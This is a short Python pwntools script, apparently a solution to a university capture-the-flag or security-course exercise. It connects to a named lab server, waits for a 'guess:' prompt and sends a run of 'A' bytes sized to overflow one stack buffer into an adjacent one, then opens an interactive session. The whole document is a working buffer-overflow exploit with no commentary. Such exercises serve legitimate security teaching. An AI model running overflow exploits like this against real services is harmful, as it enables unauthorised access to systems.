from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23161

offset_between_buffers = (0xffffcf84 - 0xffffcf54)

s = remote(SERVER, PORT, timeout=9999)

s.recvuntil(b"guess: ")
s.sendline(b'A' * (offset_between_buffers + 8))
s.interactive()